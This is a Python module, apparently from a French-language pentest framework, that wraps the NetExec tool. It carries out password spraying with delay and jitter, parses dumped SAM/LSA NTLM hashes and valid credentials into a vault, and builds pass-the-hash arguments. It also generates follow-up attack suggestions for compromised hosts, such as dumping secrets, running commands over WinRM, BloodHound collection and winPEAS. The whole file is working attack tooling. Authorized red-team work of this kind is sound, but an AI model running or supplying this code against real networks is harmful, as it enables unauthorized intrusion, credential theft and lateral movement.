import os
import re
import shutil
import subprocess
import sys
import time

from . import color
from .util import parse_target

ANSI_RE = re.compile(r"\x1b\[[0-9;?]*[ -/]*[@-~]")
PWNED_RE = re.compile(r"\(Pwn3d!\)", re.I)
PWNED_SUFFIX_RE = re.compile(r"\s*\(Pwn3d!\)\s*$", re.I)
PREFIX_RE = re.compile(r"^(?P<proto>[A-Za-z0-9_]+)\s+(?P<host>\S+)\s+(?P<port>\d+)\s+(?P<rest>.*)$")
SAM_RE = re.compile(
    r"\[\+\]\s+(?:(?P<dom>[^\\\s:]+)\\)?(?P<user>[^:\s]+):(?P<rid>\d+):"
    r"(?P<lm>[0-9a-fA-F]{32}):(?P<nt>[0-9a-fA-F]{32}):::",
    re.I,
)
CRED_RE = re.compile(
    r"\[\+\]\s+(?:(?P<dom>[^\\\s:]+)\\)?(?P<user>[^:\s]+):(?P<secret>.*\S)\s*$"
)
HASH_RE = re.compile(r"^(?:[0-9a-fA-F]{32}|[0-9a-fA-F]{32}:[0-9a-fA-F]{32})$")
AUTH_FAIL_RE = re.compile(r"\[\-\].*(?:STATUS_|logon failure|access denied|invalid)", re.I)


def strip_ansi(text):
    return ANSI_RE.sub("", text or "")


def nxc_binary():
    return shutil.which("nxc") or shutil.which("netexec")


def run_nxc(args, env=None, echo=True):
    binary = nxc_binary()
    if not binary:
        raise RuntimeError("nxc/netexec introuvable dans le PATH")
    cmd = [binary] + [str(a) for a in args]
    p = subprocess.Popen(
        cmd,
        stdin=subprocess.DEVNULL,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        env=env or os.environ.copy(),
        text=True,
        encoding="utf-8",
        errors="replace",
        bufsize=1,
    )
    lines = []
    try:
        for line in p.stdout:
            lines.append(line)
            if echo:
                try:
                    sys.stdout.write(color.colorize_line(line))
                    sys.stdout.flush()
                except Exception:
                    pass
        try:
            rc = p.wait(timeout=30)
        except subprocess.TimeoutExpired:
            p.kill()
            rc = p.wait(timeout=5)
    except KeyboardInterrupt:
        try:
            p.terminate()
            p.wait(timeout=2)
        except Exception:
            try:
                p.kill()
            except Exception:
                pass
        raise
    finally:
        try:
            if p.stdout:
                p.stdout.close()
        except Exception:
            pass
    return rc, "".join(lines)


def _split_login(dom, user):
    dom = (dom or "").strip().lstrip(".")
    user = (user or "").strip()
    if "@" in user and not dom:
        u, d = user.rsplit("@", 1)
        user, dom = u, d
    return dom, user


class _Parser:
    def __init__(self):
        self.hosts = {}
        self.creds = {}
        self.secrets = {}
        self.cred_order = []
        self.secret_order = []
        self.host_order = []
        self.raw = []

    def _host(self, host, protocol="", port=0, hostname=""):
        if not host:
            return None
        key = (str(host), str(protocol or "").upper(), int(port or 0))
        h = self.hosts.get(key)
        if h is None:
            h = {
                "host": str(host),
                "hostname": hostname or "",
                "protocol": str(protocol or "").upper(),
                "port": int(port or 0),
                "status": "seen",
                "pwned": False,
                "valid": False,
                "failed": False,
            }
            self.hosts[key] = h
            self.host_order.append(key)
        elif hostname and not h.get("hostname"):
            h["hostname"] = hostname
        return h

    def _add_cred(self, domain, user, secret, kind, ctx, pwned=False):
        domain, user = _split_login(domain, user)
        if not user or not secret:
            return None
        secret = secret.strip()
        secret_key = secret if kind == "password" else secret.lower()
        key = (domain.lower(), user.lower(), kind, secret_key)
        c = self.creds.get(key)
        if c is None:
            c = {
                "domain": domain,
                "user": user,
                "kind": kind,
                "password": secret if kind == "password" else "",
                "hash": secret if kind != "password" else "",
                "protocol": (ctx or {}).get("protocol", ""),
                "host": (ctx or {}).get("host", ""),
                "hostname": (ctx or {}).get("hostname", ""),
                "pwned": bool(pwned),
            }
            self.creds[key] = c
            self.cred_order.append(key)
        elif pwned:
            c["pwned"] = True
        return c

    def _add_secret(self, domain, user, rid, lm, nt, ctx):
        domain, user = _split_login(domain, user)
        key = (domain.lower(), user.lower(), str(rid), lm.lower(), nt.lower())
        if key in self.secrets:
            return self.secrets[key]
        s = {
            "domain": domain,
            "user": user,
            "rid": str(rid),
            "lmhash": lm,
            "nthash": nt,
            "hash": f"{lm}:{nt}",
            "protocol": (ctx or {}).get("protocol", ""),
            "host": (ctx or {}).get("host", ""),
            "hostname": (ctx or {}).get("hostname", ""),
        }
        self.secrets[key] = s
        self.secret_order.append(key)
        return s

    def feed(self, raw_line):
        line = strip_ansi(raw_line).rstrip("\r\n")
        if not line.strip():
            return
        self.raw.append(line)
        ctx = {"protocol": "", "host": "", "hostname": "", "port": 0}
        msg = line.strip()
        m = PREFIX_RE.match(msg)
        if m:
            proto = m.group("proto")
            host = m.group("host")
            port = int(m.group("port") or 0)
            rest = m.group("rest").strip()
            hostname = ""
            if rest and not rest.startswith("["):
                parts = rest.split(None, 1)
                if parts:
                    hostname = parts[0]
                    rest = parts[1] if len(parts) > 1 else ""
            msg = rest
            ctx.update({"protocol": proto.upper(), "host": host, "hostname": hostname, "port": port})
            h = self._host(host, proto, port, hostname)
        else:
            h = None

        pwned = bool(PWNED_RE.search(msg))
        sam = SAM_RE.search(msg)
        if sam:
            c = self._add_secret(
                sam.group("dom"),
                sam.group("user"),
                sam.group("rid"),
                sam.group("lm"),
                sam.group("nt"),
                ctx,
            )
            self._add_cred(
                c.get("domain") if c else sam.group("dom"),
                c.get("user") if c else sam.group("user"),
                c.get("hash") if c else "",
                "ntlm",
                ctx,
                pwned=pwned,
            )
            if h:
                h["valid"] = True
                if pwned:
                    h["pwned"] = True
                    h["status"] = "pwned"
                elif h["status"] == "seen":
                    h["status"] = "valid"
            return

        clean = PWNED_SUFFIX_RE.sub("", msg).strip()
        cred = CRED_RE.search(clean) if clean else None
        if cred:
            secret = cred.group("secret").strip()
            kind = "hash" if HASH_RE.match(secret) else "password"
            c = self._add_cred(cred.group("dom"), cred.group("user"), secret, kind, ctx, pwned=pwned)
            if c and kind == "hash":
                if ":" in secret:
                    lm, nt = secret.split(":", 1)
                    c["lmhash"], c["nthash"] = lm, nt
                else:
                    c["nthash"] = secret
            if h:
                h["valid"] = True
                if pwned:
                    h["pwned"] = True
                    h["status"] = "pwned"
                elif h["status"] == "seen":
                    h["status"] = "valid"
            return

        if h is not None:
            if pwned:
                h["pwned"] = True
                h["status"] = "pwned"
            elif AUTH_FAIL_RE.search(msg):
                h["failed"] = True
                if h["status"] in ("seen", "valid"):
                    h["status"] = "failed"
            elif re.search(r"\[\+\]", msg):
                h["valid"] = True
                if h["status"] == "seen":
                    h["status"] = "valid"

        if pwned and h is None:
            for key in reversed(self.host_order):
                self.hosts[key]["pwned"] = True
                self.hosts[key]["status"] = "pwned"
                break

    def result(self):
        return {
            "hosts": [self.hosts[k] for k in self.host_order],
            "creds": [self.creds[k] for k in self.cred_order],
            "secrets": [self.secrets[k] for k in self.secret_order],
            "pwned_hosts": sorted({h["host"] for h in self.hosts.values() if h.get("pwned")}),
            "line_count": len(self.raw),
        }


def parse_nxc_output(text):
    p = _Parser()
    for line in (text or "").splitlines():
        p.feed(line)
    return p.result()


def vault_entries(parsed, target=""):
    entries = []
    for c in parsed.get("creds") or []:
        e = dict(c)
        e["source"] = f"nxc:{target}" if target else "nxc"
        e["sources"] = [e["source"]]
        entries.append(e)
    for s in parsed.get("secrets") or []:
        e = {
            "domain": s.get("domain", ""),
            "user": s.get("user", ""),
            "kind": "ntlm",
            "password": "",
            "hash": s.get("hash", ""),
            "lmhash": s.get("lmhash", ""),
            "nthash": s.get("nthash", ""),
            "rid": s.get("rid", ""),
            "protocol": s.get("protocol", ""),
            "host": s.get("host", ""),
            "hostname": s.get("hostname", ""),
            "pwned": False,
            "source": f"nxc:{target}" if target else "nxc",
            "sources": [f"nxc:{target}" if target else "nxc"],
        }
        entries.append(e)
    return entries


def format_summary(parsed, reveal=False):
    hosts = parsed.get("hosts") or []
    creds = parsed.get("creds") or []
    secrets = parsed.get("secrets") or []
    pwned = parsed.get("pwned_hosts") or []
    lines = []
    if hosts or creds or secrets:
        lines.append(
            f"[*] NetExec: {len(hosts)} hôte(s), {len(creds)} identifiant(s), {len(secrets)} secret(s) SAM/LSA"
        )
    if pwned:
        lines.append("[+] Hôte(s) Pwn3d: " + ", ".join(pwned))
    shown = 0
    for c in creds:
        if shown >= 12:
            lines.append(f"[*] ... {len(creds) - shown} autre(s) identifiant(s) (voir 'creds')")
            break
        login = (f"{c['domain']}\\" if c.get("domain") else "") + str(c.get("user") or "")
        secret = c.get("password") or c.get("hash") or ""
        if secret and not reveal:
            secret = "***"
        host = c.get("host") or ""
        proto = c.get("protocol") or ""
        tag = " (Pwn3d!)" if c.get("pwned") else ""
        lines.append(f"  [{c.get('kind', 'cred')}] {login}:{secret} [{proto} {host}]{tag}".rstrip())
        shown += 1
    return "\n".join(lines)


def build_playbook_suggestions(target, parsed):
    try:
        target_host = parse_target(target)["host"]
    except Exception:
        target_host = ""
    seen = set()
    out = []

    def add(command, kind, reason, priority=5, **extra):
        command = str(command).strip()
        if not command or command in seen:
            return
        seen.add(command)
        entry = {
            "command": command,
            "kind": kind,
            "reason": reason,
            "priority": int(priority),
            "source": "nxc",
            "created_hint": time.time(),
        }
        entry.update(extra)
        out.append(entry)

    pwned_hosts = list(parsed.get("pwned_hosts") or [])
    for host in pwned_hosts:
        add(
            f"secrets {host}",
            "nxc",
            "Dump SAM/LSA sur un hôte Pwn3d",
            priority=1,
            tokens=["smb", host, "--sam", "--lsa"],
        )
        add(
            f"smb {host} --shares",
            "nxc",
            "Énumérer les partages SMB accessibles",
            priority=2,
            tokens=["smb", host, "--shares"],
        )
        add(
            f"winrm {host} -x whoami",
            "nxc",
            "Tester WinRM et l'exécution de commandes",
            priority=3,
            tokens=["winrm", host, "-x", "whoami"],
        )
        add(
            f"ldap {host} --users",
            "nxc",
            "Énumérer les utilisateurs via LDAP",
            priority=4,
            tokens=["ldap", host, "--users"],
        )

    domains = {str(c.get("domain") or "").lower() for c in (parsed.get("creds") or []) if c.get("domain")}
    domains |= {str(s.get("domain") or "").lower() for s in (parsed.get("secrets") or []) if s.get("domain")}
    if pwned_hosts and any(dom and dom not in (".", "workgroup") for dom in domains):
        add(
            "ad Get-DomainUser",
            "remote",
            "Énumérer les utilisateurs du domaine avec PowerView",
            priority=5,
            ps="Get-DomainUser",
        )
        add(
            "bloodhound",
            "bloodhound",
            "Collecter les données BloodHound depuis l'hôte compromis",
            priority=6,
        )
    if target_host and target_host in pwned_hosts:
        add(
            "privesc peas",
            "peas",
            "Lancer winPEAS sur l'hôte compromis",
            priority=7,
        )
    for c in parsed.get("creds") or []:
        if c.get("pwned"):
            continue
        host = c.get("host") or ""
        proto = (c.get("protocol") or "").lower()
        if host and proto in ("ldap", "winrm", "smb"):
            add(
                f"{proto} {host}",
                "nxc",
                f"Réutiliser l'identifiant valide {c.get('user')} sur {proto.upper()}",
                priority=6,
                tokens=[proto, host],
            )
    out.sort(key=lambda e: (int(e.get("priority") or 9), e.get("command") or ""))
    return out

def run_spray(targets, users, passwords, protocol="smb", delay=0, jitter=0, out=None, vault_password=None):
    out = out or color.default_out
    binary = nxc_binary()
    if not binary:
        raise RuntimeError("nxc/netexec introuvable dans le PATH")
    if isinstance(targets, str):
        targets = [targets]
    if isinstance(users, str):
        users = [users]
    if isinstance(passwords, str):
        passwords = [passwords]

    total = len(targets) * len(users) * len(passwords)
    out(f"[*] Spray {protocol.upper()} : {len(targets)} cible(s), {len(users)} user(s), {len(passwords)} password(s) = {total} tentative(s)\n")
    if delay:
        out(f"[*] Délai entre tentatives : {delay}s" + (f" (jitter +/-{jitter}s)" if jitter else "") + "\n")

    all_results = _Parser()
    attempt = 0
    interrupted = False
    for pwd in passwords:
        if interrupted:
            break
        for user in users:
            if interrupted:
                break
            for tgt in targets:
                attempt += 1
                nxc_args = [protocol, tgt, "-u", user, "-p", pwd, "--no-bruteforce"]
                out(f"[{attempt}/{total}] {user}:*** @ {tgt}\n")
                try:
                    _rc, output = run_nxc(nxc_args, echo=False)
                    for line in output.splitlines():
                        all_results.feed(line)
                        clean = strip_ansi(line).strip()
                        if "[+]" in clean:
                            out(f"  {clean}\n")
                except KeyboardInterrupt:
                    out("\n[!] Spray interrompu\n")
                    interrupted = True
                    break
                except Exception as e:
                    out(f"  [!] erreur: {e}\n")
                if delay and not interrupted:
                    actual = delay
                    if jitter:
                        import random
                        actual += random.uniform(-jitter, jitter)
                        actual = max(0.1, actual)
                    time.sleep(actual)

    parsed = all_results.result()
    creds = parsed.get("creds") or []
    pwned = parsed.get("pwned_hosts") or []

    out(f"\n[*] Spray terminé : {attempt} tentative(s)\n")
    if creds:
        out(f"[+] {len(creds)} identifiant(s) valide(s)\n")
        for c in creds:
            login = (f"{c['domain']}\\" if c.get("domain") else "") + str(c.get("user") or "")
            tag = " (Pwn3d!)" if c.get("pwned") else ""
            out(f"  [+] {login}:***{tag} (secret dans le coffre, 'creds show' pour révéler)\n")
    if pwned:
        out(f"[+] Hôte(s) Pwn3d : {', '.join(pwned)}\n")

    if creds:
        try:
            entries = vault_entries(parsed)
            if entries:
                from . import vault as vaultmod
                added, updated, _total_v = vaultmod.merge_discovered(entries, password=vault_password)
                if added or updated:
                    out(f"[+] Coffre : {added} ajouté(s), {updated} mis à jour\n")
        except Exception:
            pass

    return parsed


def cred_nxc_args(cred):
    if not isinstance(cred, dict):
        return []
    user = cred.get("user")
    secret_kind = None
    secret = ""
    if cred.get("password"):
        secret_kind = "-p"
        secret = str(cred.get("password"))
    elif cred.get("hash"):
        secret_kind = "-H"
        secret = str(cred.get("hash"))
    elif cred.get("nthash"):
        secret_kind = "-H"
        secret = str(cred.get("nthash"))
    if not user or not secret_kind or not secret:
        return []
    args = ["-u", str(user), secret_kind, secret]
    if cred.get("domain"):
        args += ["-d", str(cred.get("domain"))]
    return args

